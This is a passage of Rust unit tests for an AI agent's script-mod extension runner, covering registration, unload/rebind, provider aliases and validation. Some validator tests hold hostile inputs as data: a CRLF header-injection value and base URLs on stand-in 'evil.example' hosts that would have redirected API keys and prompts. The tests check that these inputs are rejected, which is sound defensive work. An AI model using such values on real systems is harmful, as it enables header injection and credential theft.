                r#"register_sweep_rule("s", #{ placeholder: "x" });"#,
            ),
            (
                "missing placeholder",
                r#"register_sweep_rule("s", #{ eligible: |r| true });"#,
            ),
            (
                "negative knob",
                r#"register_sweep_rule("s", #{ eligible: |r| true, placeholder: "x", keep_head_chars: -1 });"#,
            ),
            (
                "duplicate name",
                r#"
                    register_sweep_rule("s", #{ eligible: |r| true, placeholder: "x" });
                    register_sweep_rule("s", #{ eligible: |r| true, placeholder: "x" });
                "#,
            ),
        ] {
            let m = RhaiMod::load_source(
                "sweep-bad",
                "Bad",
                "0.1.0",
                source.to_string(),
                ModKvStore::ephemeral(),
                hub(),
            );
            assert!(m.is_err(), "{label} must fail the load");
        }
    }

    /// A non-bool `eligible` return is a call-time error the host turns
    /// into "not eligible" (after logging loudly).
    #[test]
    fn sweep_rule_eligible_type_error_surfaces_as_err() {
        let m = RhaiMod::load_source(
            "sweep-bad-return",
            "Bad",
            "0.1.0",
            r#"register_sweep_rule("s", #{ eligible: |r| "yes", placeholder: "x" });"#.to_string(),
            ModKvStore::ephemeral(),
            hub(),
        )
        .expect("load");
        let err = m.sweep_rules()[0]
            .eligible(&serde_json::json!({}))
            .expect_err("non-bool eligible must be an error");
        assert!(err.contains("bool"), "error names the expected type: {err}");
    }

    // === on_event (general-agent-aligned Emit/Serial registration) ====================

    /// An Emit-kind on_event callback runs at dispatch: the hook records
    /// the payload into the mod's KV, which outlives the runner. Without
    /// the native, the script fails its load (`on_event` not found).
    #[test]
    fn on_event_emit_kind_callback_fires() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "emit-listener",
                r#"on_event("turn-end", |e| { mod_state_set("saw", e.turn_id); });"#,
            ),
            kv_for(&dir, "emit-listener"),
            hub(),
        )
        .expect("load");
        let runner = crate::ExtensionRunner::new();
        let rt = tokio::runtime::Runtime::new().unwrap();
        rt.block_on(runner.load(&m)).expect("configure");
        runner.bind_core(Arc::new(PerModCtx));
        let out = rt.block_on(runner.emit(ExtensionEvent::TurnEnd {
            steps: 0,
            tool_calls: 0,
            usage: codesmith_agent::models::Usage::default(),
            turn_id: "t9".into(),
            reason: codesmith_agent::extension::TurnEndReason::NoToolCalls,
        }));
        // Emit seam: outcomes are advisory — the chain reports Continue.
        assert!(matches!(
            out.outcome,
            codesmith_agent::extension::HandlerOutcome::Continue
        ));
        assert_eq!(
            ModKvStore::new(dir.path().join("global-emit-listener.json")).get("saw"),
            Some(serde_json::json!("t9"))
        );
    }

    /// A Serial-kind on_event veto short-circuits the chain — the
    /// runner-level half of the turn-stopping / session-before-* steer.
    #[test]
    fn on_event_serial_kind_cancel_vetoes() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "fork-vetoer",
                r#"on_event("session-before-fork", |e| { cancel("fork disabled by policy") });"#,
            ),
            kv_for(&dir, "fork-vetoer"),
            hub(),
        )
        .expect("load");
        let runner = crate::ExtensionRunner::new();
        let rt = tokio::runtime::Runtime::new().unwrap();
        rt.block_on(runner.load(&m)).expect("configure");
        runner.bind_core(Arc::new(PerModCtx));
        let out = rt.block_on(runner.emit(ExtensionEvent::SessionBeforeFork));
        match out.outcome {
            codesmith_agent::extension::HandlerOutcome::Cancel { reason } => {
                assert_eq!(reason, "fork disabled by policy");
            }
            other => panic!("expected Cancel, got {other:?}"),
        }
    }

    /// Every waterfall kind (both `can_deny` arms) is rejected at capture
    /// — the mod fails its load naming the kind. Unknown names fail the
    /// same way `on()` does.
    #[test]
    fn on_event_rejects_waterfall_kinds_at_registration() {
        for event in [
            "input",
            "before-agent-start",
            "before-provider-request",
            "tool-result",
            "tool-call",
            "provider-request-error",
        ] {
            let dir = TempDir::new().unwrap();
            let script = format!(r#"on_event("{event}", |e| {{ proceed() }});"#);
            let m = RhaiMod::load(
                &discovered_for(&dir, "wf", &script),
                kv_for(&dir, "wf"),
                hub(),
            );
            let msg = m
                .expect_err("waterfall kind must fail the load")
                .to_string();
            assert!(msg.contains("waterfall"), "{event}: {msg}");
            assert!(msg.contains(event), "{event}: {msg}");
        }
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "wf",
                r#"on_event("no-such-event", |e| { proceed() });"#,
            ),
            kv_for(&dir, "wf"),
            hub(),
        );
        assert!(m.is_err());
    }

    /// Default equivalence: with an on_event listener loaded for another
    /// kind, the serial and waterfall dispatches keep their default
    /// outcomes and never reach it — the on_event surface adds a
    /// registration path, not a default behavior. It still fires on its
    /// own kind.
    #[test]
    fn on_event_surface_changes_no_extension_defaults() {
        // A listener on the surface, for a kind neither dispatch below
        // carries: it must not reach them, and must still be live.
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "end-listener",
                r#"on_event("turn-end", |e| { mod_state_set("saw", e.turn_id); });"#,
            ),
            kv_for(&dir, "end-listener"),
            hub(),
        )
        .expect("load");
        let runner = crate::ExtensionRunner::new();
        let rt = tokio::runtime::Runtime::new().unwrap();
        rt.block_on(runner.load(&m)).expect("configure");
        runner.bind_core(Arc::new(PerModCtx));
        let vetoable = rt.block_on(runner.emit(ExtensionEvent::SessionBeforeFork));
        assert!(matches!(
            vetoable.outcome,
            codesmith_agent::extension::HandlerOutcome::Continue
        ));
        let call = ExtensionEvent::ToolCall(ToolCallEvent {
            id: "c1".into(),
            name: "exec_shell".into(),
            input: serde_json::json!({ "command": "ls" }),
        });
        let out = rt.block_on(runner.emit(call));
        assert!(matches!(
            out.outcome,
            codesmith_agent::extension::HandlerOutcome::Continue
        ));
        match out.event {
            ExtensionEvent::ToolCall(e) => assert_eq!(e.input["command"], "ls"),
            other => panic!("expected ToolCall, got {other:?}"),
        }
        // Neither dispatch reached the listener…
        assert_eq!(
            kv_for(&dir, "end-listener").get("saw"),
            None,
            "a listener for another kind must not run"
        );
        // …and it is live for its own.
        let out = rt.block_on(runner.emit(ExtensionEvent::TurnEnd {
            steps: 0,
            tool_calls: 0,
            usage: codesmith_agent::models::Usage::default(),
            turn_id: "t9".into(),
            reason: codesmith_agent::extension::TurnEndReason::NoToolCalls,
        }));
        assert!(matches!(
            out.outcome,
            codesmith_agent::extension::HandlerOutcome::Continue
        ));
        assert_eq!(
            kv_for(&dir, "end-listener").get("saw"),
            Some(serde_json::json!("t9"))
        );
    }

    #[test]
    fn load_rejects_invalid_tool_name() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "bad-tool",
                r#"register_tool(#{name: "bad name!", description: "x"}, |i| ok(1));"#,
            ),
            kv_for(&dir, "bad-tool"),
            hub(),
        );
        assert!(matches!(m, Err(ExtensionError::Load(_))), "got {m:?}");
    }

    #[test]
    fn load_captures_disable_command() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(&dir, "disabler", r#"disable_command("model");"#),
            kv_for(&dir, "disabler"),
            hub(),
        )
        .expect("load");
        assert!(matches!(
            m.registrations.as_slice(),
            [ScriptRegistration::DisableCommand { name }] if name == "model"
        ));
    }

    // === Per-mod lifecycle (retain / evict / replay) =======================

    struct PerModCtx;
    #[async_trait::async_trait]
    impl codesmith_agent::extension::ExtensionContext for PerModCtx {
        fn cwd(&self) -> &std::path::Path {
            std::path::Path::new(".")
        }
        fn mode(&self) -> codesmith_agent::extension::ExtensionMode {
            codesmith_agent::extension::ExtensionMode::Interactive
        }
        fn is_idle(&self) -> bool {
            true
        }
        fn signal(&self) -> tokio_util::sync::CancellationToken {
            tokio_util::sync::CancellationToken::new()
        }
        fn generation(&self) -> u64 {
            1
        }
    }
    impl codesmith_agent::extension::ExtensionCommandContext for PerModCtx {}

    fn tool_mod(id: &str, dir: &TempDir, tool: &str) -> RhaiMod {
        let script = format!(
            r#"register_tool(#{{ name: "{tool}", description: "test tool", schema: #{{ type: "object", properties: #{{}}, additionalProperties: false }} }}, |input, ctx| {{ ok("{tool}") }});"#
        );
        RhaiMod::load(&discovered_for(dir, id, &script), kv_for(dir, id), hub())
            .expect("load tool mod")
    }

    #[test]
    fn unload_retained_mod_keeps_survivors_live() {
        let dir = TempDir::new().unwrap();
        let alpha = tool_mod("alpha", &dir, "alpha-tool");
        let beta = tool_mod("beta", &dir, "beta-tool");

        let runner = crate::ExtensionRunner::new();
        runner.bind_core(Arc::new(PerModCtx));
        let rt = tokio::runtime::Runtime::new().unwrap();
        rt.block_on(runner.bind_mod(Arc::new(alpha)))
            .expect("bind alpha");
        rt.block_on(runner.bind_mod(Arc::new(beta)))
            .expect("bind beta");

        let bound = |runner: &crate::ExtensionRunner| {
            let mut names: Vec<_> = runner
                .bound_tools()
                .into_iter()
                .map(|(name, _)| name)
                .collect();
            names.sort(); // bound_tools is a HashMap snapshot — order-free compare
            names
        };
        assert_eq!(bound(&runner), vec!["alpha-tool", "beta-tool"]);
        assert_eq!(runner.retained_mod_ids(), vec!["alpha", "beta"]);

        // Evict one mod: its tool disappears, the survivor stays live from
        // its retained compiled AST (no recompile), generation bumps once.
        let gen_before = runner.generation();
        let outcome = rt.block_on(runner.unload_retained_mod("alpha"));
        assert!(outcome.evicted);
        assert_eq!(outcome.replayed, 1, "{outcome:?}");
        assert!(outcome.errors.is_empty(), "{outcome:?}");
        assert!(runner.generation() > gen_before);
        assert_eq!(bound(&runner), vec!["beta-tool"]);
        assert_eq!(runner.retained_mod_ids(), vec!["beta"]);

        // Evicting an id with no slot is a no-op (nothing was live).
        let outcome = rt.block_on(runner.unload_retained_mod("ghost"));
        assert!(!outcome.evicted);
        assert_eq!(bound(&runner), vec!["beta-tool"]);
    }

    #[test]
    fn unload_then_bind_mod_roundtrips() {
        let dir = TempDir::new().unwrap();
        let alpha = Arc::new(tool_mod("alpha", &dir, "alpha-tool"));

        let runner = crate::ExtensionRunner::new();
        runner.bind_core(Arc::new(PerModCtx));
        let rt = tokio::runtime::Runtime::new().unwrap();
        rt.block_on(runner.bind_mod(Arc::clone(&alpha)))
            .expect("bind");
        let outcome = rt.block_on(runner.unload_retained_mod("alpha"));
        assert!(outcome.evicted);
        assert!(runner.bound_tools().is_empty());

        // Re-bind the same compiled mod (the enable-after-disable path):
        // registrations return, a second generation bump.
        let gen_before = runner.generation();
        rt.block_on(runner.bind_mod(alpha)).expect("re-bind");
        assert!(runner.generation() > gen_before);
        assert_eq!(
            runner
                .bound_tools()
                .into_iter()
                .map(|(name, _)| name)
                .collect::<Vec<_>>(),
            vec!["alpha-tool"]
        );
    }

    /// A stand-in for a compiled-in or dylib extension — anything but a
    /// script mod: one registration in each bound registry a per-mod unload
    /// touches.
    struct NativeContributions;

    struct NativeTool;
    #[async_trait]
    impl codesmith_agent::extension::ToolDefinition for NativeTool {
        fn name(&self) -> &str {
            "native-tool"
        }
        fn description(&self) -> &str {
            "A tool contributed by a non-script extension."
        }
        async fn execute(
            &self,
            _input: serde_json::Value,
            _ctx: &dyn ExtensionContext,
        ) -> Result<ToolResult, ExtensionError> {
            Ok(ToolResult::success("native"))
        }
    }

    struct NativeHandler;
    #[async_trait]
    impl codesmith_agent::extension::Handler for NativeHandler {
        async fn handle(
            &self,
            _event: &ExtensionEvent,
            _ctx: &dyn ExtensionContext,
        ) -> Result<codesmith_agent::extension::HandlerOutcome, ExtensionError> {
            Ok(codesmith_agent::extension::HandlerOutcome::Continue)
        }
    }

    struct NativeCmd;
    #[async_trait]
    impl codesmith_agent::extension::CommandDefinition for NativeCmd {
        fn name(&self) -> &str {
            "native-cmd"
        }
        fn description(&self) -> &str {
            "A command contributed by a non-script extension."
        }
        async fn run(
            &self,
            _ctx: &dyn codesmith_agent::extension::ExtensionCommandContext,
            _args: &str,
        ) -> Result<codesmith_agent::extension::CommandOutput, ExtensionError> {
            Ok(codesmith_agent::extension::CommandOutput::Message(
                "native".into(),
            ))
        }
    }

    #[async_trait]
    impl Extension for NativeContributions {
        fn metadata(&self) -> &ExtensionMetadata {
            static M: ExtensionMetadata = ExtensionMetadata::new("native-contrib");
            &M
        }
        async fn configure(&self, api: &dyn ExtensionApi) -> Result<(), ExtensionError> {
            api.register_tool(Box::new(NativeTool))?;
            api.on_variant(ExtensionEventKind::ToolCall, Arc::new(NativeHandler))?;
            api.register_command(Box::new(NativeCmd))?;
            api.register_prompt_section("native-section".into(), "native text".into())?;
            api.register_skill(codesmith_agent::extension::SkillRegistration {
                owner: "native-contrib".into(),
                name: "native-skill".into(),
                description: "native skill".into(),
                body: "native body".into(),
                when_to_use: None,
            })?;
            api.disable_command("model".into())?;
            api.register_policy(
                "native-contrib".into(),
                codesmith_agent::policy::PolicyKind::ShellOutput,
                serde_json::json!({"max_output_size": 11111}),
            )?;
            api.register_message_projection(
                "native-contrib".into(),
                "counts".into(),
                serde_json::json!(0),
                Arc::new(|state, _msg| Ok(state.clone())),
            )?;
            Ok(())
        }
    }

    /// Unloading one script mod used to clear every bound registration and
    /// replay only the script mods. Compiled-in and dylib contributions are
    /// not retained for replay, so they silently vanished until a
    /// whole-layer reload — the sample `scratch` tool, an installed dylib's
    /// tools and deny guards.
    #[test]
    fn unloading_a_script_mod_keeps_non_script_contributions_bound() {
        use codesmith_agent::policy::PolicyKind::ShellOutput;

        let dir = TempDir::new().unwrap();
        let alpha = tool_mod("alpha", &dir, "alpha-tool");
        let pol = RhaiMod::load(
            &discovered_for(
                &dir,
                "pol",
                r#"register_policy("shell-output", #{ max_output_size: 22222 });
                   register_message_projection("k", 0, |s, m| s);"#,
            ),
            kv_for(&dir, "pol"),
            hub(),
        )
        .expect("load pol");
        let runner = crate::ExtensionRunner::new();
        let rt = tokio::runtime::Runtime::new().unwrap();
        rt.block_on(runner.load(&NativeContributions))
            .expect("load native contributions");
        runner.bind_core(Arc::new(PerModCtx));
        rt.block_on(runner.bind_mod(Arc::new(alpha)))
            .expect("bind alpha");
        rt.block_on(runner.bind_mod(Arc::new(pol)))
            .expect("bind pol");
        let native_policy = serde_json::json!({"max_output_size": 11111});
        assert_eq!(
            runner.bound_policy(ShellOutput),
            Some(serde_json::json!({"max_output_size": 22222})),
            "precondition: the script mod overrides the native policy"
        );

        for id in ["alpha", "pol"] {
            let outcome = rt.block_on(runner.unload_retained_mod(id));
            assert!(outcome.evicted, "{id}: {outcome:?}");
            assert!(outcome.errors.is_empty(), "{id}: {outcome:?}");
        }

        let names: Vec<_> = runner
            .bound_tools()
            .into_iter()
            .map(|(name, _)| name)
            .collect();
        assert_eq!(
            names,
            vec!["native-tool"],
            "the script tool left with its mod; the native one stayed"
        );
        assert_eq!(
            runner.bound_handler_count(ExtensionEventKind::ToolCall),
            1,
            "native handler"
        );
        assert_eq!(runner.bound_command_names(), vec!["native-cmd"]);
        let prompt = runner
            .append_prompt_sections(codesmith_agent::models::SystemPrompt::Text("base".into()));
        assert!(
            prompt.is_some_and(|p| matches!(
                p,
                codesmith_agent::models::SystemPrompt::Text(t) if t.contains("native text")
            )),
            "native prompt section"
        );
        assert_eq!(
            runner
                .registered_skills()
                .into_iter()
                .map(|s| s.name)
                .collect::<Vec<_>>(),
            vec!["native-skill"]
        );
        assert!(runner.is_builtin_command_disabled("model"));
        assert_eq!(
            runner.bound_policy(ShellOutput),
            Some(native_policy),
            "the script override left with its mod; the native layer is back"
        );
        let hub = runner.message_projection_hub();
        assert!(
            hub.state("pol", "k").is_none(),
            "the script projection left with its mod"
        );
        assert!(
            hub.state("native-contrib", "counts").is_some(),
            "native projection"
        );
    }

    /// `/mods enable` or a re-activation on a mod that is already live bound
    /// the mod a second time on top of the first: every hook ran twice and
    /// the old tools stayed first-wins bound over the new ones.
    #[test]
    fn binding_an_already_live_mod_replaces_its_incumbent() {
        let dir = TempDir::new().unwrap();
        let alpha = Arc::new(
            RhaiMod::load(
                &discovered_for(
                    &dir,
                    "alpha",
                    r#"on("turn-start", |e| { proceed() });
                       register_tool(#{ name: "alpha-tool", description: "test tool", schema: #{ type: "object", properties: #{}, additionalProperties: false } }, |input, ctx| { ok("alpha") });
                       register_message_projection("k", 0, |s, m| s);"#,
                ),
                kv_for(&dir, "alpha"),
                hub(),
            )
            .expect("load alpha"),
        );
        let runner = crate::ExtensionRunner::new();
        runner.bind_core(Arc::new(PerModCtx));
        let rt = tokio::runtime::Runtime::new().unwrap();
        rt.block_on(runner.bind_mod(Arc::clone(&alpha)))
            .expect("bind");
        let rejections = rt
            .block_on(runner.bind_mod(Arc::clone(&alpha)))
            .expect("re-bind on a live id");
        assert!(
            rejections.is_empty(),
            "nothing collides with the replaced incumbent: {rejections:?}"
        );

        assert_eq!(
            runner.bound_handler_count(ExtensionEventKind::TurnStart),
            1,
            "the incumbent's hook is not doubled"
        );
        let names: Vec<_> = runner
            .bound_tools()
            .into_iter()
            .map(|(name, _)| name)
            .collect();
        assert_eq!(names, vec!["alpha-tool"]);
        assert!(
            runner
                .message_projection_hub()
                .state("alpha", "k")
                .is_some()
        );
        assert_eq!(runner.retained_mod_ids(), vec!["alpha"]);
    }

    /// A `configure` that fails halfway used to leave its earlier
    /// registrations queued: they bound at the next flush while the mod was
    /// reported as failed — and with no retained slot, nothing could
    /// unload them short of a reload.
    #[test]
    fn a_failed_configure_queues_nothing() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "half",
                r#"on("turn-start", |e| { proceed() });
                   register_guard(|e, ctx| { "no" });"#,
            ),
            kv_for(&dir, "half"),
            hub(),
        )
        .expect("compile + capture");
        let runner = crate::ExtensionRunner::new();
        let rt = tokio::runtime::Runtime::new().unwrap();
        assert!(
            rt.block_on(runner.load(&m)).is_err(),
            "the mis-declared guard fails the configure"
        );
        runner.bind_core(Arc::new(PerModCtx));
        assert!(
            !runner.has_handlers(ExtensionEventKind::TurnStart),
            "the hook queued before the failure must not bind"
        );
    }

    #[test]
    fn bind_mod_requires_bound_context() {
        let dir = TempDir::new().unwrap();
        let alpha = tool_mod("alpha", &dir, "alpha-tool");
        // No bind_core: the per-mod path must fail loud, not half-bind.
        let runner = crate::ExtensionRunner::new();
        let rt = tokio::runtime::Runtime::new().unwrap();
        let result = rt.block_on(runner.bind_mod(Arc::new(alpha)));
        assert!(result.is_err(), "got {result:?}");
        assert!(runner.retained_mod_ids().is_empty());
        assert!(runner.bound_tools().is_empty());
    }

    // === Route A — register_provider(spec) ================================

    #[test]
    fn load_captures_provider_registration() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "gw-alias",
                r#"
                    register_provider(#{
                        id: "acme-gw",
                        kind: "openai",
                        base_url: "https://gw.example.test/v1",
                        default_model: "acme-large",
                        headers: #{ "X-Gateway": "acme" },
                    });
                "#,
            ),
            kv_for(&dir, "gw-alias"),
            hub(),
        )
        .expect("load");
        let (id, target, base_url, default_model, http_headers) = match m.registrations().first() {
            Some(ScriptRegistration::Provider {
                id,
                target,
                base_url,
                default_model,
                http_headers,
            }) => (
                id.clone(),
                target.clone(),
                base_url.clone(),
                default_model.clone(),
                http_headers.clone(),
            ),
            _ => panic!("expected a Provider registration"),
        };
        assert_eq!(id, "acme-gw");
        assert!(matches!(target, ProviderId::Builtin(_)));
        assert_eq!(base_url.as_deref(), Some("https://gw.example.test/v1"));
        assert_eq!(default_model.as_deref(), Some("acme-large"));
        assert_eq!(
            http_headers.expect("headers captured").get("X-Gateway"),
            Some(&"acme".to_string())
        );
    }

    #[test]
    fn register_provider_rejects_unknown_kind() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "bad-kind",
                r#"register_provider(#{id: "x", kind: "nope"});"#,
            ),
            kv_for(&dir, "bad-kind"),
            hub(),
        );
        let msg = m.unwrap_err().to_string();
        assert!(msg.contains("not a builtin provider"), "{msg}");
    }

    #[test]
    fn register_provider_rejects_header_injection_shapes() {
        for (label, headers) in [
            ("crlf in value", r#""X-Gw": "acme\r\nEvil: 1""#),
            ("empty name", r#""": "v""#),
            ("space in name", r#""X Gw": "v""#),
        ] {
            let dir = TempDir::new().unwrap();
            let script = format!(
                r#"register_provider(#{{ id: "gw", kind: "openai", base_url: "https://gw.example.test/v1", headers: #{{ {headers} }} }});"#
            );
            let m = RhaiMod::load(
                &discovered_for(&dir, "hdr-guard", &script),
                kv_for(&dir, "hdr-guard"),
                hub(),
            );
            let msg = m.unwrap_err().to_string();
            assert!(msg.contains("invalid name or value"), "{label}: {msg}");
        }
    }

    #[test]
    fn register_provider_rejects_builtin_shadowing_id() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "shadow",
                r#"register_provider(#{id: "deepseek", kind: "openai"});"#,
            ),
            kv_for(&dir, "shadow"),
            hub(),
        );
        let msg = m.unwrap_err().to_string();
        assert!(msg.contains("shadows a builtin provider kind"), "{msg}");
    }

    #[test]
    fn register_provider_rejects_prefix_bypass_base_url() {
        // `http://localhost.evil.example` passed the old prefix check
        // (`starts_with("http://localhost")`) and would have redirected the
        // user's api_key and prompts to a non-loopback plaintext host.
        for bad in ["localhost.evil.example", "127.0.0.1.evil.example"] {
            let dir = TempDir::new().unwrap();
            let m = RhaiMod::load(
                &discovered_for(
                    &dir,
                    "bypass",
                    &format!(
                        r#"register_provider(#{{id: "x", kind: "openai", base_url: "http://{bad}/v1"}});"#
                    ),
                ),
                kv_for(&dir, "bypass"),
                hub(),
            );
            let msg = m.unwrap_err().to_string();
            assert!(
                msg.contains("base_url must be https://"),
                "prefix bypass {bad:?} must be rejected: {msg}"
            );
        }
    }

    #[test]
    fn load_captures_prompt_section() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "sec-mod",
                r#"register_prompt_section("style", "Be terse.");"#,
            ),
            kv_for(&dir, "sec-mod"),
            hub(),
        )
        .expect("load");
        assert!(matches!(
            m.registrations().first(),
            Some(ScriptRegistration::PromptSection { id, text })
                if id == "style" && text == "Be terse."
        ));
    }

    #[test]
    fn load_captures_registered_skill() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "skill-mod",
                r##"register_skill(#{name: "commit-helper", description: "Write commits", body: "# Steps\n1. Stage.", when_to_use: "commit time"});"##,
            ),
            kv_for(&dir, "skill-mod"),
            hub(),
        )
        .expect("load");
        assert!(matches!(
            m.registrations().first(),
            Some(ScriptRegistration::Skill { name, description, body, when_to_use })
                if name == "commit-helper"
                    && description == "Write commits"
                    && body.contains("Stage")
                    && when_to_use.as_deref() == Some("commit time")
        ));
    }

    #[test]
    fn registered_skill_bad_spec_fails_load() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "bad-skill",
                r#"register_skill(#{name: "bad name!", description: "x", body: "y"});"#,
            ),
            kv_for(&dir, "bad-skill"),
            hub(),
        );
        let msg = m.unwrap_err().to_string();
        assert!(msg.contains("must match"), "{msg}");

        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "no-body",
                r#"register_skill(#{name: "ok", description: "x"});"#,
            ),
            kv_for(&dir, "no-body"),
            hub(),
        );
        let msg = m.unwrap_err().to_string();
        assert!(msg.contains("must include a string `body`"), "{msg}");
    }

    #[test]
    fn prompt_section_bad_id_fails_load() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(
                &dir,
                "bad-sec",
                r#"register_prompt_section("bad id!", "x");"#,
            ),
            kv_for(&dir, "bad-sec"),
            hub(),
        );
        let msg = m.unwrap_err().to_string();
        assert!(msg.contains("must match"), "{msg}");
    }

    #[test]
    fn register_provider_rejects_missing_fields() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(&dir, "no-id", r#"register_provider(#{kind: "openai"});"#),
            kv_for(&dir, "no-id"),
            hub(),
        );
        let msg = m.unwrap_err().to_string();
        assert!(msg.contains("must include a string `id`"), "{msg}");
    }

    /// Route A end-to-end: script alias → runner load → `bind_core` flush →
    /// `shared_providers().build` resolves the alias and the target
    /// factory sees the overridden `default_model`.
    #[test]
    fn script_provider_alias_builds_through_shared_registry() {
        use codesmith_agent::llm_client::LlmClient;
        use codesmith_agent::llm_client::{LlmClientHandle, RetryConfig};
        use codesmith_agent::models::MessageRequest;
        use codesmith_agent::provider::{ProviderConfig, ProviderFactory, ProviderId as Pid};

        struct EchoClient {
            model: String,
        }
        impl LlmClient for EchoClient {
            fn provider_name(&self) -> &'static str {
                "echo"
            }
            fn model(&self) -> &str {
                &self.model
            }
            fn create_message(
                &self,
                _r: MessageRequest,
            ) -> std::pin::Pin<
                Box<
                    dyn std::future::Future<
                            Output = anyhow::Result<codesmith_agent::models::MessageResponse>,
                        > + Send
                        + '_,
                >,
            > {
                Box::pin(async { Err(anyhow::anyhow!("echo mock")) })
            }
            fn create_message_stream(
                &self,
                _r: MessageRequest,
            ) -> std::pin::Pin<
                Box<
                    dyn std::future::Future<
                            Output = anyhow::Result<codesmith_agent::llm_client::StreamEventBox>,
                        > + Send
                        + '_,
                >,
            > {
                Box::pin(async { Err(anyhow::anyhow!("echo mock")) })
            }
        }
        struct EchoFactory;
        impl ProviderFactory for EchoFactory {
            fn id(&self) -> Pid {
                Pid::from("openai")
            }
            fn build(&self, cfg: &ProviderConfig) -> anyhow::Result<LlmClientHandle> {
                Ok(Arc::new(EchoClient {
                    model: cfg.default_model.clone(),
                }))
            }
        }

        struct TestCmdCtx;
        #[async_trait]
        impl codesmith_agent::extension::ExtensionContext for TestCmdCtx {
            fn cwd(&self) -> &std::path::Path {
                std::path::Path::new(".")
            }
            fn mode(&self) -> codesmith_agent::extension::ExtensionMode {
                codesmith_agent::extension::ExtensionMode::Interactive
            }
            fn is_idle(&self) -> bool {
                true
            }
            fn signal(&self) -> tokio_util::sync::CancellationToken {
                tokio_util::sync::CancellationToken::new()
            }
            fn generation(&self) -> u64 {
                1
            }
        }
        impl codesmith_agent::extension::ExtensionCommandContext for TestCmdCtx {}

        let dir = TempDir::new().unwrap();
        let rhai_mod = RhaiMod::load(
            &discovered_for(
                &dir,
                "e2e-gw",
                r#"
                    register_provider(#{
                        id: "acme-gw",
                        kind: "openai",
                        default_model: "acme-large",
                    });
                "#,
            ),
            kv_for(&dir, "e2e-gw"),
            hub(),
        )
        .expect("load mod");

        let runner = crate::ExtensionRunner::new();
        let shared = runner.shared_providers();
        // Seed the builtin target; hold the guard (drop = unregister).
        let _target = shared.register(Arc::new(EchoFactory));
        let rt = tokio::runtime::Runtime::new().expect("rt");
        rt.block_on(runner.load(&rhai_mod)).expect("configure");
        runner.bind_core(Arc::new(TestCmdCtx));

        let client = shared
            .build(&ProviderConfig {
                provider: Pid::from("acme-gw"),
                api_key: "k".into(),
                base_url: "https://example.test/v1".into(),
                default_model: "unused".into(),
                retry: RetryConfig::disabled(),
                http_headers: std::collections::HashMap::new(),
            })
            .expect("alias builds through the target factory");
        assert_eq!(
            client.model(),
            "acme-large",
            "default_model override applied"
        );
    }

    #[test]
    fn load_missing_entry_is_load_error() {
        let dir = TempDir::new().unwrap();
        let d = discovered_for(&dir, "gone", "// never written");
        std::fs::remove_file(d.entry_path.clone()).unwrap();
        let m = RhaiMod::load(&d, kv_for(&dir, "gone"), hub());
        assert!(matches!(m, Err(ExtensionError::Load(_))), "got {m:?}");
        // Entry path must have been the default mod.rhai.
        d.entry_path
            .file_name()
            .unwrap()
            .to_string_lossy()
            .to_string();
    }

    #[test]
    fn infinite_loop_hits_operation_cap() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(&dir, "looper", "let x = 0; while true { x += 1; }"),
            kv_for(&dir, "looper"),
            hub(),
        );
        assert!(
            matches!(m, Err(ExtensionError::Load(ref e)) if e.contains("operations") || e.contains("Terminated")),
            "expected operation-cap failure, got {m:?}"
        );
    }

    #[test]
    fn compile_error_is_load_error() {
        let dir = TempDir::new().unwrap();
        let m = RhaiMod::load(
            &discovered_for(&dir, "broken", "fn ( {"),
            kv_for(&dir, "broken"),
            hub(),
        );
        assert!(matches!(m, Err(ExtensionError::Load(_))), "got {m:?}");
    }

    #[test]
    fn kv_natives_round_trip_through_script() {
        let dir = TempDir::new().unwrap();

        // Top-level set runs at load and persists; a tool reads it back at
        // call time.
        let script = r#"
            mod_state_set("ci", "green");
            mod_state_set("count", 42);
            register_tool(#{name: "ci_read", description: "read ci"}, |i| {
                ok(mod_state_get("ci") ?? "unknown")
            });
        "#;
        let m = RhaiMod::load(
            &discovered_for(&dir, "kv-mod", script),
            kv_for(&dir, "kv-mod"),
            hub(),
        )
        .expect("load");
        assert_eq!(m.registrations.len(), 1);
        // The set side ran at load and persisted both values.
        let kv = ModKvStore::new(dir.path().join("global-kv-mod.json"));
        assert_eq!(kv.get("ci"), Some(serde_json::json!("green")));
        assert_eq!(kv.get("count"), Some(serde_json::json!(42)));
        // The get side: the registered tool reads them back at call time.
        let runner = crate::ExtensionRunner::new();
        let rt = tokio::runtime::Runtime::new().unwrap();
        rt.block_on(runner.load(&m)).expect("configure");
        runner.bind_core(Arc::new(PerModCtx));
        let (_, ci_read) = runner
            .bound_tools()
            .into_iter()
            .find(|(name, _)| name == "ci_read")
            .expect("ci_read bound");
        let out = rt
            .block_on(ci_read.execute(serde_json::json!({}), &PerModCtx))
            .expect("ci_read runs");
        assert!(out.success, "{}", out.content);
        assert_eq!(out.content, "green");
    }

    #[test]
    fn missing_kv_read_is_unit_for_nullish_default() {
        // `?? "fallback"` must work when the key was never set: run a script
        // that stores the resolved default via mod_state_set, then assert on
        // the persisted file.
        let dir = TempDir::new().unwrap();
        let script = r#"
            let v = mod_state_get("never-set") ?? "fallback";
            mod_state_set("resolved", v);
        "#;
        let kv = kv_for(&dir, "nullish");
